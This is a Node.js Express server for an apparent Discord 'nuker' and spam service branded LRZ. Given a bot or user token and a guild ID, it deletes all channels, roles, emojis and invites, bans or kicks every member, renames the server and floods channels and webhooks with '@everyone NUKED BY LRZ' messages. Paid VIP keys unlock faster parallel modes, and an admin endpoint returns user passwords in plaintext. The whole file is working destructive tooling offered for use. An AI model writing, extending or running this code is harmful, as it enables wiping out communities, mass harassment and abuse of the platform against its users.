// server.js — Node 18+ (native fetch), Express 4.x
// Struktur: server.js di root, index.html di ./public/
// npm i express cors multer && node server.js

const express = require('express');
const cors = require('cors');
const multer = require('multer');
const path = require('path');
const crypto = require('crypto');

const app = express();
const PORT = process.env.PORT || 3000;
const ADMIN_KEY = process.env.ADMIN_KEY || 'lrz-admin-CHANGE-ME';
const DISCORD_API = 'https://discord.com/api/v10';

app.use(cors({
  origin: '*',
  allowedHeaders: ['Content-Type', 'Authorization'],
  methods: ['GET', 'POST', 'OPTIONS']
}));
app.use(express.json({ limit: '25mb' }));

/* ---- STATIC + ROOT (harus sebelum route lain) ---- */
const PUBLIC_DIR = path.join(__dirname, 'public');
app.use(express.static(PUBLIC_DIR));

app.get('/', (req, res) => {
  res.sendFile(path.join(PUBLIC_DIR, 'index.html'));
});

const upload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 8 * 1024 * 1024 }
});

/* ---------- state (in-memory, ganti DB buat production) ---------- */
const users = new Map();
const blacklist = new Set();
const vipKeys = new Set();

/* ---------- Discord fetch + rate-limit ---------- */
async function discord(method, endpoint, token, body, isBot = true) {
  const auth = isBot ? `Bot ${token}` : token;
  let attempt = 0;
  while (attempt < 5) {
    const res = await fetch(DISCORD_API + endpoint, {
      method,
      headers: {
        'Authorization': auth,
        'Content-Type': 'application/json',
        'User-Agent': 'DiscordBot (https://lrz.local, 1.0)'
      },
      body: body ? JSON.stringify(body) : undefined
    });
    if (res.status === 429) {
      const data = await res.json().catch(() => ({}));
      await new Promise(r => setTimeout(r, (data.retry_after || 1) * 1000));
      attempt++;
      continue;
    }
    return res;
  }
  throw new Error('Discord rate-limit exceeded retries');
}

/* ---------- action handlers ---------- */

async function actionPing(payload, res) {
  return res.json({ ok: true, pong: true, ts: Date.now() });
}

async function actionValidate(payload, res) {
  const { token, isBot } = payload;
  if (!token) return res.status(400).json({ message: 'token required' });
  const r = await discord('GET', '/users/@me', token, null, isBot !== false);
  if (!r.ok) return res.status(r.status).json({ message: 'invalid token' });
  const u = await r.json();
  return res.json({
    id: u.id,
    username: u.username + (u.discriminator && u.discriminator !== '0' ? '#' + u.discriminator : ''),
    isBot: !!u.bot
  });
}

async function actionNuke(payload, res) {
  const { token, guild, name, channelName, channels, messages } = payload;
  if (!token || !guild) return res.status(400).json({ message: 'token & guild required' });

  const chCount = Math.min(parseInt(channels) || 50, 500);
  const msgCount = Math.min(parseInt(messages) || 1, 20);
  const chName = (channelName || 'nuked').slice(0, 90);

  if (name) {
    await discord('PATCH', `/guilds/${guild}`, token, { name: name.slice(0, 100) }).catch(() => {});
  }

  const listRes = await discord('GET', `/guilds/${guild}/channels`, token);
  if (listRes.ok) {
    const list = await listRes.json();
    for (const ch of list) {
      await discord('DELETE', `/channels/${ch.id}`, token).catch(() => {});
    }
  }

  const created = [];
  for (let i = 0; i < chCount; i++) {
    const r = await discord('POST', `/guilds/${guild}/channels`, token, {
      name: `${chName}-${i + 1}`, type: 0
    });
    if (r.ok) created.push(await r.json());
  }

  const spamMsg = name || 'NUKED BY LRZ';
  for (const ch of created) {
    for (let m = 0; m < msgCount; m++) {
      await discord('POST', `/channels/${ch.id}/messages`, token, { content: spamMsg }).catch(() => {});
    }
  }

  return res.json({ message: `nuked ${created.length} channels`, ok: true });
}

async function actionMassSpam(payload, res) {
  const { token, channel, msg, amount } = payload;
  if (!token || !channel || !msg) return res.status(400).json({ message: 'missing fields' });

  const n = Math.min(parseInt(amount) || 10, 1000);
  let sent = 0, failed = 0;
  for (let i = 0; i < n; i++) {
    const r = await discord('POST', `/channels/${channel}/messages`, token, { content: msg });
    if (r.ok) sent++; else failed++;
  }
  return res.json({ message: `sent ${sent}, failed ${failed}`, ok: true });
}

async function actionSpam(payload, res) {
  const { url, msg, amount } = payload;
  if (!url || !msg) return res.status(400).json({ message: 'url & msg required' });

  const n = Math.min(parseInt(amount) || 999, 5000);
  let sent = 0, failed = 0;
  for (let i = 0; i < n; i++) {
    try {
      const r = await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ content: msg })
      });
      if (r.ok || r.status === 204) sent++;
      else if (r.status === 429) {
        const d = await r.json().catch(() => ({}));
        await new Promise(rr => setTimeout(rr, (d.retry_after || 1) * 1000));
        i--;
      } else failed++;
    } catch { failed++; }
    if (i % 50 === 0) await new Promise(r => setTimeout(r, 100));
  }
  return res.json({ message: `webhook spam sent ${sent}, failed ${failed}`, ok: true });
}

async function actionVipWebhookSpam(payload, res) {
  const { url, msg, amount, whName, whAvatar } = payload;
  if (!url || !msg) return res.status(400).json({ message: 'url & msg required' });

  const n = Math.min(parseInt(amount) || 100, 5000);
  let sent = 0, failed = 0;

  if (whName) {
    await fetch(url, {
      method: 'PATCH',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ name: whName })
    }).catch(() => {});
  }

  const workers = Array.from({ length: 10 }, async () => {
    const per = Math.ceil(n / 10);
    for (let i = 0; i < per; i++) {
      try {
        const body = { content: msg };
        if (whAvatar && i === 0) body.avatar_url = whAvatar;
        const r = await fetch(url, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(body)
        });
        if (r.ok || r.status === 204) sent++;
        else if (r.status === 429) {
          const d = await r.json().catch(() => ({}));
          await new Promise(rr => setTimeout(rr, (d.retry_after || 1) * 1000));
          i--;
        } else failed++;
      } catch { failed++; }
    }
  });
  await Promise.all(workers);

  return res.json({ message: `VIP webhook spam sent ${sent}, failed ${failed}`, ok: true });
}

async function actionVipNuke(payload, res) {
  const {
    token, guild, subAction, msg, channelName, channelCount,
    roleName, roleCount, slowmode, avatarBase64, serverDescription
  } = payload;
  if (!token || !guild) return res.status(400).json({ message: 'token & guild required' });

  const safeMsg = msg || '@everyone NUKED BY LRZ';
  const nCh = Math.min(parseInt(channelCount) || 50, 500);
  const nRoles = Math.min(parseInt(roleCount) || 10, 250);
  const results = [];
  const push = (t) => results.push(t);

  try {
    switch (subAction) {
      case 'full_nuke': {
        const body = {};
        if (payload.name) body.name = payload.name.slice(0, 100);
        if (serverDescription) body.description = serverDescription.slice(0, 300);
        if (avatarBase64) body.icon = avatarBase64;
        if (Object.keys(body).length)
          await discord('PATCH', `/guilds/${guild}`, token, body).catch(() => {});
        push('renamed server');

        const listRes = await discord('GET', `/guilds/${guild}/channels`, token);
        if (listRes.ok) {
          const list = await listRes.json();
          for (const ch of list) {
            await discord('DELETE', `/channels/${ch.id}`, token).catch(() => {});
          }
          push(`deleted ${list.length} channels`);
        }

        const created = [];
        for (let i = 0; i < nCh; i++) {
          const r = await discord('POST', `/guilds/${guild}/channels`, token, {
            name: (channelName || 'nuked') + '-' + (i + 1), type: 0
          });
          if (r.ok) created.push(await r.json());
        }
        push(`created ${created.length} channels`);

        for (const ch of created) {
          await discord('POST', `/channels/${ch.id}/messages`, token, { content: safeMsg }).catch(() => {});
        }
        push('spammed channels');

        const rolesRes = await discord('GET', `/guilds/${guild}/roles`, token);
        if (rolesRes.ok) {
          const roles = await rolesRes.json();
          for (const role of roles) {
            if (role.name === '@everyone' || role.managed) continue;
            await discord('DELETE', `/guilds/${guild}/roles/${role.id}`, token).catch(() => {});
          }
          push('deleted roles');
        }
        break;
      }

      case 'nuke_spam': {
        const created = [];
        for (let i = 0; i < nCh; i++) {
          const r = await discord('POST', `/guilds/${guild}/channels`, token, {
            name: (channelName || 'nuked') + '-' + (i + 1), type: 0
          });
          if (r.ok) created.push(await r.json());
        }
        for (const ch of created) {
          await discord('POST', `/channels/${ch.id}/messages`, token, { content: safeMsg }).catch(() => {});
        }
        push(`created ${created.length} + spammed`);
        break;
      }

      case 'ban_all': {
        const memRes = await discord('GET', `/guilds/${guild}/members?limit=1000`, token);
        if (memRes.ok) {
          const mem = await memRes.json();
          for (const m of mem) {
            if (m.user.bot) continue;
            await discord('PUT', `/guilds/${guild}/bans/${m.user.id}`, token).catch(() => {});
          }
          push(`banned ${mem.length}`);
        }
        break;
      }

      case 'kick_all': {
        const memRes = await discord('GET', `/guilds/${guild}/members?limit=1000`, token);
        if (memRes.ok) {
          const mem = await memRes.json();
          for (const m of mem) {
            if (m.user.bot) continue;
            await discord('DELETE', `/guilds/${guild}/members/${m.user.id}`, token).catch(() => {});
          }
          push(`kicked ${mem.length}`);
        }
        break;
      }

      case 'spam': {
        const listRes = await discord('GET', `/guilds/${guild}/channels`, token);
        if (listRes.ok) {
          const list = await listRes.json();
          for (const ch of list) {
            if (ch.type !== 0) continue;
            for (let i = 0; i < 5; i++) {
              await discord('POST', `/channels/${ch.id}/messages`, token, { content: safeMsg }).catch(() => {});
            }
          }
          push('spammed text channels');
        }
        break;
      }

      case 'del_channels': {
        const listRes = await discord('GET', `/guilds/${guild}/channels`, token);
        if (listRes.ok) {
          const list = await listRes.json();
          for (const ch of list) {
            await discord('DELETE', `/channels/${ch.id}`, token).catch(() => {});
          }
          push(`deleted ${list.length} channels`);
        }
        break;
      }

      case 'del_roles': {
        const rolesRes = await discord('GET', `/guilds/${guild}/roles`, token);
        if (rolesRes.ok) {
          const roles = await rolesRes.json();
          let d = 0;
          for (const role of roles) {
            if (role.name === '@everyone' || role.managed) continue;
            const r = await discord('DELETE', `/guilds/${guild}/roles/${role.id}`, token).catch(() => null);
            if (r && r.ok) d++;
          }
          push(`deleted ${d} roles`);
        }
        break;
      }

      case 'rename_server': {
        await discord('PATCH', `/guilds/${guild}`, token, {
          name: (safeMsg || 'LRZ DESTROYED').slice(0, 100)
        });
        push('renamed server');
        break;
      }

      case 'rename_channels': {
        const listRes = await discord('GET', `/guilds/${guild}/channels`, token);
        if (listRes.ok) {
          const list = await listRes.json();
          for (const ch of list) {
            await discord('PATCH', `/channels/${ch.id}`, token, {
              name: (channelName || 'nuked-by-lrz').slice(0, 90)
            }).catch(() => {});
          }
          push(`renamed ${list.length} channels`);
        }
        break;
      }

      case 'rename_roles': {
        const rolesRes = await discord('GET', `/guilds/${guild}/roles`, token);
        if (rolesRes.ok) {
          const roles = await rolesRes.json();
          for (const role of roles) {
            if (role.name === '@everyone' || role.managed) continue;
            await discord('PATCH', `/guilds/${guild}/roles/${role.id}`, token, {
              name: (roleName || 'HACKED').slice(0, 100)
            }).catch(() => {});
          }
          push('renamed roles');
        }
        break;
      }

      case 'add_roles': {
        for (let i = 0; i < nRoles; i++) {
          await discord('POST', `/guilds/${guild}/roles`, token, {
            name: `${roleName || 'NUKED'}-${i + 1}`,
            color: 0xff0000
          }).catch(() => {});
        }
        push(`created ${nRoles} roles`);
        break;
      }

      case 'add_50_roles': {
        for (let i = 0; i < 50; i++) {
          await discord('POST', `/guilds/${guild}/roles`, token, {
            name: `NUKED-${i + 1}`, color: 0xff0000
          }).catch(() => {});
        }
        push('created 50 roles');
        break;
      }

      case 'del_emojis': {
        const eRes = await discord('GET', `/guilds/${guild}/emojis`, token);
        if (eRes.ok) {
          const em = await eRes.json();
          for (const e of em) {
            await discord('DELETE', `/guilds/${guild}/emojis/${e.id}`, token).catch(() => {});
          }
          push(`deleted ${em.length} emojis`);
        }
        break;
      }

      case 'add_categories': {
        for (let i = 0; i < 20; i++) {
          await discord('POST', `/guilds/${guild}/channels`, token, {
            name: `${channelName || 'LRZ SECTION'}-${i + 1}`, type: 4
          }).catch(() => {});
        }
        push('created 20 categories');
        break;
      }

      case 'add_channels': {
        for (let i = 0; i < nCh; i++) {
          await discord('POST', `/guilds/${guild}/channels`, token, {
            name: `${channelName || 'nuked'}-${i + 1}`, type: 0
          }).catch(() => {});
        }
        push(`created ${nCh} channels`);
        break;
      }

      case 'enable_slowmode': {
        const s = Math.min(parseInt(slowmode) || 5, 21600);
        const listRes = await discord('GET', `/guilds/${guild}/channels`, token);
        if (listRes.ok) {
          const list = await listRes.json();
          for (const ch of list) {
            if (ch.type !== 0) continue;
            await discord('PATCH', `/channels/${ch.id}`, token, {
              rate_limit_per_user: s
            }).catch(() => {});
          }
          push(`slowmode ${s}s on all text channels`);
        }
        break;
      }

      case 'del_invites': {
        const iRes = await discord('GET', `/guilds/${guild}/invites`, token);
        if (iRes.ok) {
          const inv = await iRes.json();
          for (const v of inv) {
            await discord('DELETE', `/invites/${v.code}`, token).catch(() => {});
          }
          push(`deleted ${inv.length} invites`);
        }
        break;
      }

      case 'bypass_nuke': {
        const body = {};
        if (serverDescription) body.description = serverDescription.slice(0, 300);
        if (avatarBase64) body.icon = avatarBase64;
        if (Object.keys(body).length)
          await discord('PATCH', `/guilds/${guild}`, token, body).catch(() => {});

        const listRes = await discord('GET', `/guilds/${guild}/channels`, token);
        if (listRes.ok) {
          const list = await listRes.json();
          await Promise.all(list.map(ch =>
            discord('DELETE', `/channels/${ch.id}`, token).catch(() => {})
          ));
          push(`deleted ${list.length} channels (parallel)`);
        }

        const created = [];
        const batch = 10;
        for (let i = 0; i < nCh; i += batch) {
          const chunk = await Promise.all(
            Array.from({ length: Math.min(batch, nCh - i) }, (_, k) =>
              discord('POST', `/guilds/${guild}/channels`, token, {
                name: `${channelName || 'nuked'}-${i + k + 1}`, type: 0
              }).then(r => r.ok ? r.json() : null).catch(() => null)
            )
          );
          created.push(...chunk.filter(Boolean));
        }
        push(`created ${created.length} channels`);

        await Promise.all(created.map(ch =>
          discord('POST', `/channels/${ch.id}/messages`, token, { content: safeMsg }).catch(() => {})
        ));
        push('spammed channels');
        break;
      }

      default:
        return res.status(400).json({ message: 'unknown subAction: ' + subAction });
    }
  } catch (e) {
    return res.status(500).json({ message: 'error: ' + e.message, ok: false });
  }

  return res.json({ message: results.join(' | ') || 'done', ok: true });
}

/* ---------- admin actions ---------- */

async function actionCheckAdmin(payload, res) {
  if (payload.key !== ADMIN_KEY) return res.status(403).json({ message: 'invalid admin key' });
  return res.json({ ok: true });
}

async function actionGetUsers(payload, res) {
  if (payload.adminKey !== ADMIN_KEY) return res.status(403).json({ message: 'invalid admin key' });
  return res.json({
    users: [...users.entries()].map(([username, v]) => ({
      username, password: v.password, vip: v.vip
    }))
  });
}

async function actionGetBlacklist(payload, res) {
  if (payload.adminKey !== ADMIN_KEY) return res.status(403).json({ message: 'invalid admin key' });
  return res.json({ blacklist: [...blacklist].map(u => ({ username: u })) });
}

async function actionBlacklistUser(payload, res) {
  if (payload.adminKey !== ADMIN_KEY) return res.status(403).json({ message: 'invalid admin key' });
  if (payload.username) blacklist.add(payload.username);
  return res.json({ ok: true });
}

async function actionUnblacklistUser(payload, res) {
  if (payload.adminKey !== ADMIN_KEY) return res.status(403).json({ message: 'invalid admin key' });
  blacklist.delete(payload.username);
  return res.json({ ok: true });
}

async function actionGenerateVip(payload, res) {
  if (payload.adminKey !== ADMIN_KEY) return res.status(403).json({ message: 'invalid admin key' });
  const key = 'LRZ-' + crypto.randomBytes(8).toString('hex').toUpperCase();
  vipKeys.add(key);
  return res.json({ key, ok: true });
}

/* ---------- dispatcher ---------- */
const HANDLERS = {
  ping: actionPing,
  validate: actionValidate,
  nuke: actionNuke,
  mass_spam: actionMassSpam,
  spam: actionSpam,
  vip_webhook_spam: actionVipWebhookSpam,
  vip_nuke: actionVipNuke,
  check_admin: actionCheckAdmin,
  get_users: actionGetUsers,
  get_blacklist: actionGetBlacklist,
  blacklist_user: actionBlacklistUser,
  unblacklist_user: actionUnblacklistUser,
  generate_vip: actionGenerateVip
};

app.post('/api/execute', async (req, res) => {
  const { action } = req.body || {};
  const handler = HANDLERS[action];
  if (!handler) {
    return res.status(400).json({ message: 'unknown action: ' + action });
  }
  try {
    await handler(req.body, res);
  } catch (e) {
    if (!res.headersSent) {
      res.status(500).json({ message: 'handler error: ' + e.message });
    }
  }
});

app.get('/api/health', (req, res) => {
  res.json({ ok: true, ts: Date.now(), uptime: process.uptime() });
});

/* 404 fallback — taruh PALING BAWAH */
app.use((req, res) => {
  res.status(404).send('Not found: ' + req.method + ' ' + req.path);
});

app.listen(PORT, () => {
  console.log(`[LRZ] server running on http://localhost:${PORT}`);
  console.log(`[LRZ] admin key: ${ADMIN_KEY}`);
  console.log(`[LRZ] serving static from: ${PUBLIC_DIR}`);
});
